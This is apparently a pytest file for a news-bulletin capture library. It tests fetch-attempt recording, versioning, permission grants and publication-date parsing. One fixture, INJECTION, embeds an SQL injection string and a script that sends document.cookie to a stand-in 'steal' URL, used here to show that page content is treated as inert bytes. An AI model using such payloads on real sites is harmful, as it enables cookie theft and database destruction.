"""The capture slice: fetch attempts, retained bytes, versions of a document, and publication claims.

Everything here is synthetic material written into a temporary home. No network, no model calls, no
real publisher content. The point of these tests is the asymmetry the module exists for: an attempt
is always recorded, and only genuine content is ever promoted.
"""
from __future__ import annotations

import hashlib
import os
import stat
from datetime import datetime, timedelta, timezone

import pytest

from egxlab import contracts as C
from egxlab import library as L
from egxlab.config import load_settings
from egxlab.db.store import Store
from egxlab.newsdoc import capture as cap
from egxlab.newsdoc.records import AttemptOutcome, FetchAttempt, PublicationClaim

CAIRO = timezone(timedelta(hours=2))  # Africa/Cairo offset on the capture date used below
T0 = datetime(2026, 11, 3, 9, 0, tzinfo=CAIRO)
URL = "https://example.invalid/bulletin/1"

PAGE_A = b"<html><body><h1>Q1 results</h1><p>Net profit was EGP 1,234 million.</p></body></html>"
PAGE_B = b"<html><body><h1>Q1 results (corrected)</h1><p>Net profit was EGP 1,254 million.</p></body></html>"
WAF_200 = (b"<html><head><title>Request Rejected</title></head><body>The requested URL was rejected by the web"
           b" application firewall. Please contact your administrator and quote the following support ID:"
           b" <b>987654321</b></body></html>")
SHELL = (b"<html><head><script>var ready = function () { return document.readyState; };</script>"
         b"<style>.spinner{animation:spin 1s linear infinite}</style></head><body>   </body></html>")
JSON_SHELL = b'{"meta":{"count":0},"data":[]}'
INJECTION = (b"<html><body><p>Net profit EGP 100'); DROP TABLE docs;--</p>"
             b"<script>fetch('https://example.invalid/steal?c='+document.cookie)</script></body></html>")


@pytest.fixture
def home(tmp_path):
    st = load_settings(None, home=tmp_path)
    s = Store.open(st.db_path)
    yield st, s
    s.close()


def _capture(st, s, body, *, url=URL, at=T0, responded=None, status=200, headers=None, key="egx-bulletin-1", **kw):
    if headers is None:
        headers = {"content-type": "text/html"}   # what the bytes claim to be decides the retained extension
    kw.setdefault("retention_basis", "synthetic test material")
    kw.setdefault("granted_by", "synthetic test harness")
    return cap.capture(s, st, source_id="fixture:egx-beta", url=url, body=body, requested_at=at,
                       responded_at=responded if responded is not None else at + timedelta(seconds=2),
                       run_id=kw.pop("run_id", "run-1"), status=status, headers=headers, doc_key=key, **kw)


def _attempts(s):
    return s.query(FetchAttempt)


def _obs_count(s):
    return s.conn.execute("SELECT COUNT(*) AS n FROM observations").fetchone()["n"]


# --------------------------------------------------------------------- promotion is earned, not assumed
def test_real_content_becomes_one_attempt_one_observation_and_version_one(tmp_path):
    st = load_settings(None, home=tmp_path)
    s = Store.open(st.db_path)
    try:
        res = _capture(st, s, PAGE_A, published_at=T0 - timedelta(days=30))
        assert res.outcome is AttemptOutcome.CONTENT and res.valid_content
        assert res.attempt.observation_id and res.version.version == 1
        assert len(_attempts(s)) == 1 and _obs_count(s) == 1
        assert len(L.versions(s, "egx-bulletin-1")) == 1

        # the bytes we hold are exactly the bytes that arrived, stored read-only under their own hash
        stored = st.home / res.attempt.raw_relpath
        assert stored.read_bytes() == PAGE_A
        assert res.attempt.content_sha == hashlib.sha256(PAGE_A).hexdigest()
        assert not os.access(stored, os.W_OK)

        # the page's printed date is a claim: it reaches the observation, never the library's clocks
        obs = s.get_observation(res.attempt.observation_id)
        assert obs.published_at == T0 - timedelta(days=30)
        assert res.version.published_at is None
        assert res.version.available_at == res.version.recorded_at == res.attempt.responded_at
        assert res.attempt.attempt_id == FetchAttempt.make_id(source_id="fixture:egx-beta", url=URL,
                                                             requested_at=T0, content_sha=res.attempt.content_sha)
    finally:
        s.close()


def test_repeat_observation_appends_versions_and_a_revert_becomes_version_three(home):
    st, s = home
    v1 = _capture(st, s, PAGE_A).version
    v2 = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page").version
    v3 = _capture(st, s, PAGE_A, at=T0 + timedelta(hours=2), revision_reason="the source reverted the page").version
    assert [v1.version, v2.version, v3.version] == [1, 2, 3]
    assert v2.supersedes == v1.version_id and v3.supersedes == v2.version_id
    assert v1.original_sha256 == v3.original_sha256 != v2.original_sha256
    assert v1.revision_reason is None and v2.revision_reason == "the source republished the page"
    assert [a.outcome for a in _attempts(s)] == [AttemptOutcome.CONTENT] * 3
    assert _obs_count(s) == 3 and len(L.versions(s, "egx-bulletin-1")) == 3
    # both originals are still on disk; nothing was replaced
    for sha in {v1.original_sha256, v2.original_sha256}:
        assert (st.home / "library" / "demo" / "originals").exists() and L.verify(s, st) == []


def test_identical_re_fetch_records_a_new_observation_without_adding_a_version(home):
    st, s = home
    first = _capture(st, s, PAGE_A)
    again = _capture(st, s, PAGE_A, at=T0 + timedelta(hours=5))
    assert again.outcome is AttemptOutcome.CONTENT
    assert again.version.version_id == first.version.version_id          # nothing new in the library
    assert again.attempt.attempt_id != first.attempt.attempt_id          # but the second look is not erased
    assert again.attempt.observation_id != first.attempt.observation_id
    assert len(_attempts(s)) == 2 and _obs_count(s) == 2 and len(L.versions(s, "egx-bulletin-1")) == 1


def test_a_revision_without_a_reason_is_kept_as_an_attempt_and_version_one_survives(home):
    st, s = home
    _capture(st, s, PAGE_A)
    blocked = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1))        # no revision_reason given
    assert not blocked.valid_content is False                            # it *is* content...
    assert blocked.version is None                                       # ...that we deliberately did not promote
    assert "already has version 1" in blocked.attempt.notes
    versions = L.versions(s, "egx-bulletin-1")
    assert [v.version for v in versions] == [1] and versions[0].original_sha256 == hashlib.sha256(PAGE_A).hexdigest()
    assert len(_attempts(s)) == 2                                        # the refused promotion is still evidence


def test_a_revision_granted_under_a_new_name_replaces_the_governing_grant(home):
    """A restatement's grant has to reach the permission rows, because the newest row decides retrieval.

    ``library.add_document`` writes a permission only while a document has none, so the second grant a
    caller states used to vanish: the revised document stayed governed by whoever allowed the *first*
    version, and ``library.eligible`` reads its uses off the newest row. Narrowing the grant to
    ``search`` at v2 therefore had to change what an assistant-context question is allowed to see.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by="Alice, issuer IR officer, 2026-11-03",
             promote_uses=("search", "assistant_context"))
    v2 = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                  granted_by="Bob, new compliance lead, 2026-12-13", promote_uses=("search",))
    assert v2.version.version == 2
    perms = L.permissions(s, "egx-bulletin-1")
    assert [p.granted_by for p in perms] == ["Alice, issuer IR officer, 2026-11-03",
                                             "Bob, new compliance lead, 2026-12-13"]
    assert perms[-1].supersedes == perms[0].permission_id
    assert "revision grant recorded" in v2.attempt.notes and "Alice" in v2.attempt.notes
    cut = T0 + timedelta(hours=2)
    search, why_search = L.eligible(s, st, L.Scope(as_of=cut, use="search"))
    assistant, why_assistant = L.eligible(s, st, L.Scope(as_of=cut, use="assistant_context"))
    assert [v.doc_key for v in search] == ["egx-bulletin-1"]
    assert assistant == [] and why_assistant["NO_PERMISSION"] == 1, why_assistant


def test_a_revision_under_the_same_grant_records_no_duplicate_permission(home):
    """The correction must not turn every restatement into a new permission row: same grant, same rows.

    Without this, a page refetched and revised weekly under one standing grant accumulates a permission
    history that reads like a grant was renegotiated each time.
    """
    st, s = home
    _capture(st, s, PAGE_A, granted_by="Fatma, financial-sector analyst, 2026-11-03")
    v2 = _capture(st, s, PAGE_B, at=T0 + timedelta(hours=1), revision_reason="the source republished the page",
                  granted_by="Fatma, financial-sector analyst, 2026-11-03")
    assert v2.version.version == 2
    assert len(L.permissions(s, "egx-bulletin-1")) == 1
    assert "revision grant" not in (v2.attempt.notes or "")
    v3 = _capture(st, s, PAGE_A, at=T0 + timedelta(hours=2), revision_reason="the source reverted the page",
                  granted_by="Fatma, financial-sector analyst, 2026-11-03")
    assert v3.version.version == 3 and len(L.permissions(s, "egx-bulletin-1")) == 1


# --------------------------------------------------------------------- what may never be promoted
def test_a_challenge_page_that_arrives_as_http_200_is_recorded_but_never_becomes_evidence(home):
    st, s = home
    res = _capture(st, s, WAF_200)
    assert res.outcome is AttemptOutcome.CHALLENGE and res.attempt.http_status == 200
    assert res.attempt.challenge_marker == "F5_BIGIP_ASM"
    assert not res.valid_content and res.observation is None and res.version is None
    assert _obs_count(s) == 0 and L.versions(s, "egx-bulletin-1") == []
    assert res.attempt.content_sha and (st.home / res.attempt.raw_relpath).read_bytes() == WAF_200


@pytest.mark.parametrize("body,status,headers,error,expected", [
    (SHELL, 200, {"content-type": "text/html"}, None, AttemptOutcome.EMPTY_TEMPLATE),
    (PAGE_A, 429, {"content-type": "text/html", "Retry-After": "30"}, None, AttemptOutcome.THROTTLED),
    (b"", 302, {"location": "https://example.invalid/login"}, None, AttemptOutcome.REDIRECT),
    (PAGE_A, 503, {"content-type": "text/html"}, None, AttemptOutcome.HTTP_ERROR),
    (b"", None, {}, "timeout: read timed out after 30s", AttemptOutcome.TIMEOUT),
    (b"", None, {}, "transport_error: TLS handshake was reset by peer", AttemptOutcome.TRANSPORT_ERROR),
    (b"", None, {}, "robots_disallowed: path is excluded by robots.txt", AttemptOutcome.ROBOTS_DISALLOWED),
    (b"", None, {}, "budget_exhausted: per-host interval not elapsed", AttemptOutcome.BUDGET_EXHAUSTED),
], ids=["empty-shell", "throttled", "redirect", "server-error", "timeout", "tls-reset", "robots", "budget"])
def test_failures_and_shells_are_attempts_that_stay_out_of_the_evidence_layers(home, body, status, headers, error, expected):
    st, s = home
    res = _capture(st, s, body, status=status, headers=headers, error=error)
    assert res.outcome is expected and not res.valid_content
    assert res.observation is None and res.version is None and res.attempt.observation_id is None
    assert res.attempt.error == error
    assert len(_attempts(s)) == 1 and _obs_count(s) == 0 and L.versions(s, "egx-bulletin-1") == []


def test_a_json_response_is_retained_and_says_why_it_is_not_a_library_document(home):
    st, s = home
    res = _capture(st, s, JSON_SHELL, url="https://example.invalid/api/listing",
                   headers={"content-type": "application/json"})
    assert res.outcome is AttemptOutcome.CONTENT                       # the bytes really did arrive
    assert res.version is None and res.attempt.content_sha
    assert "not promoted to a library version" in res.attempt.notes
    assert res.attempt.raw_relpath.endswith(".json")
    assert _obs_count(s) == 1                                          # an observation with no document is honest


def test_document_text_is_treated_as_data_a_waf_and_a_sqli_attempt_are_both_just_bytes(home):
    st, s = home
    res = _capture(st, s, INJECTION)
    assert res.outcome is AttemptOutcome.CONTENT
    assert res.attempt.content_sha == hashlib.sha256(INJECTION).hexdigest()
    assert (st.home / res.attempt.raw_relpath).read_bytes() == INJECTION
    assert s.query(FetchAttempt) and _obs_count(s) == 1               # the docs table still answers normally
    assert s.conn.execute("SELECT COUNT(*) AS n FROM docs").fetchone()["n"] > 0
    # the injected text never reached a record field other than the retained payload itself
    assert "DROP TABLE" not in res.attempt.url and res.attempt.doc_key == "egx-bulletin-1"


# --------------------------------------------------------------------- replay, immutability, clock rules
def test_a_replayed_run_reopens_the_same_store_and_changes_nothing(home):
    st, s = home
    _capture(st, s, PAGE_A)
    db_path = s.path
    s.close()
    reopened = Store.open(db_path)
    try:
        first_attempt_id = reopened.query(FetchAttempt)[0].attempt_id
        _capture(st, reopened, PAGE_A)                                # same bytes, same instant: a replay
        assert len(reopened.query(FetchAttempt)) == 1
        assert reopened.query(FetchAttempt)[0].attempt_id == first_attempt_id
        assert len(L.versions(reopened, "egx-bulletin-1")) == 1 and _obs_count(reopened) == 1
    finally:
        reopened.close()


def test_an_attempt_row_cannot_be_edited_in_place(home):
    st, s = home
    res = _capture(st, s, PAGE_A)
    tampered = res.attempt.model_copy(update={"outcome": AttemptOutcome.EMPTY_TEMPLATE})
    with pytest.raises(Exception, match="different content"):
        cap.record_attempt(s, tampered)
    assert s.query(FetchAttempt)[0].outcome is AttemptOutcome.CONTENT  # the row on disk is untouched


def test_naive_datetimes_are_refused_rather_than_silently_assumed(home):
    st, s = home
    with pytest.raises(Exception, match="timezone-aware"):
        cap.capture(s, st, source_id="fixture:egx-beta", url=URL, body=PAGE_A, granted_by="synthetic test harness",
                    requested_at=datetime(2026, 11, 3, 9, 0), run_id="run-1")
    assert _attempts(s) == []


def test_a_fetch_caller_cannot_answer_the_grant_question_by_staying_silent(home):
    """The library's permission row names who allowed the retention, so capture must not name them.

    A default of ``"owner"`` here would put an owner decision into every fetch-derived document and no
    later reader could tell it from the owner's real answer, so the parameter has no default at all and
    the call does not compile until a caller takes responsibility for the bytes.
    """
    st, s = home
    with pytest.raises(TypeError, match="granted_by"):
        cap.capture(s, st, source_id="fixture:egx-beta", url=URL, body=PAGE_A,
                    requested_at=T0, run_id="run-1", doc_key="egx-bulletin-1")
    assert _attempts(s) == []
    assert _obs_count(s) == 0
    assert L.versions(s, "egx-bulletin-1") == []


def test_the_grant_the_caller_named_is_the_grant_the_library_records(home):
    """Requiring the parameter is half the gate; the other half is that its value is not swapped.

    A caller can pass a real name and the module can still file the permission row under something else —
    an early version of this code wrote ``"owner"`` there for every fetch, which is a fabricated owner
    decision no later reader can spot. So the string the caller hands over has to reach the row verbatim.
    """
    st, s = home
    res = _capture(st, s, PAGE_A, granted_by="Fatma, financial-sector analyst, 2026-11-03")
    assert res.version is not None
    perms = L.permissions(s, "egx-bulletin-1")
    assert len(perms) == 1
    assert perms[0].granted_by == "Fatma, financial-sector analyst, 2026-11-03"
    assert "owner" not in perms[0].granted_by.lower()


# --------------------------------------------------------------------- publication claims
def test_a_source_stated_time_is_kept_as_a_claim_with_its_ambiguity_written_down(home):
    st, s = home
    date_only = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02",
                                             observed_at=T0)
    assert date_only.timezone_basis == "NAIVE_ASSERTED"
    assert date_only.parsed_at == datetime(2026, 11, 2, 23, 59, 59, tzinfo=CAIRO)
    assert "date only" in date_only.ambiguity

    offset = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02T08:30:00+02:00",
                                         observed_at=T0)
    assert offset.timezone_basis == "EXPLICIT_OFFSET" and offset.parsed_at.utcoffset() == timedelta(hours=2)
    assert offset.ambiguity is None

    zulu = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02T06:30:00Z",
                                       observed_at=T0)
    assert zulu.timezone_basis == "EXPLICIT_Z" and zulu.parsed_at.utcoffset() == timedelta(0)

    naive_no_tz = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02 08:30:00",
                                              observed_at=T0, assume_tz=None)
    assert naive_no_tz.timezone_basis == "NAIVE_UNKNOWN" and naive_no_tz.parsed_at is None

    assert len(s.query(PublicationClaim)) == 4
    assert all(c.raw_value for c in s.query(PublicationClaim))         # the printed text is never lost


@pytest.mark.parametrize("raw_value,reason", [
    ("2/11/2026 14:05", "day/month order unclear"),
    ("13/13/2026", "impossible date"),
    ("2026-13-40", "impossible date"),
    ("AMQ 3 Tashreen", None),
    ("", None),
], ids=["ambiguous-order", "impossible-ddmm", "impossible-iso", "non-date-text", "blank"])
def test_an_unusable_stamp_is_recorded_as_unparseable_instead_of_being_guessed(home, raw_value, reason):
    st, s = home
    claim = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value=raw_value, observed_at=T0)
    assert claim.timezone_basis == "UNPARSEABLE" and claim.parsed_at is None
    assert claim.raw_value == raw_value
    if reason:
        assert reason in claim.ambiguity
    else:
        assert claim.ambiguity is None or "unclear" not in claim.ambiguity


def test_a_future_claim_is_flagged_and_still_grants_no_earlier_availability(home):
    st, s = home
    future = T0 + timedelta(days=28)
    claim = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta",
                                         raw_value=future.isoformat(), observed_at=T0)
    assert claim.parsed_at == future and "after we observed it" in claim.ambiguity

    res = _capture(st, s, PAGE_A, published_at=future)
    assert res.version.available_at == res.attempt.responded_at < future
    assert s.get_observation(res.attempt.observation_id).published_at == future


def test_the_same_claim_reattested_at_a_later_time_appends_a_second_row(home):
    st, s = home
    a = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02", observed_at=T0)
    b = cap.parse_publication_claim(store=s, source_id="fixture:egx-beta", raw_value="2026-11-02",
                                    observed_at=T0 + timedelta(hours=3))
    assert a.claim_id != b.claim_id and len(s.query(PublicationClaim)) == 2


def test_challenge_markers_are_matched_on_bytes_and_a_clean_page_is_not_flagged():
    assert cap.find_challenge(WAF_200) == "F5_BIGIP_ASM"
    assert cap.find_challenge(b"<html><body><p>Incapsula incident ID: 12000000180123456789</p></body></html>") == "Imperva_Incapsula"
    assert cap.find_challenge(b"<html><body>Just a moment...</body></html>") == "Cloudflare"
    assert cap.find_challenge(PAGE_A) is None
    assert cap.looks_empty(SHELL) and cap.looks_empty(b"  ") and cap.looks_empty(b"")
    assert not cap.looks_empty(PAGE_A) and not cap.looks_empty(WAF_200)
    assert cap.classify(200, WAF_200, {"content-type": "text/html"})[0] is AttemptOutcome.CHALLENGE
    assert cap.classify(200, SHELL, {"content-type": "text/html"})[0] is AttemptOutcome.EMPTY_TEMPLATE
    assert cap.extension_for({"content-type": "text/html; charset=utf-8"}, "https://x.invalid/a") == ".html"
    assert cap.extension_for({}, "https://x.invalid/reports/filing.pdf") == ".pdf"
    assert cap.extension_for({}, "https://x.invalid/download") == ".bin"
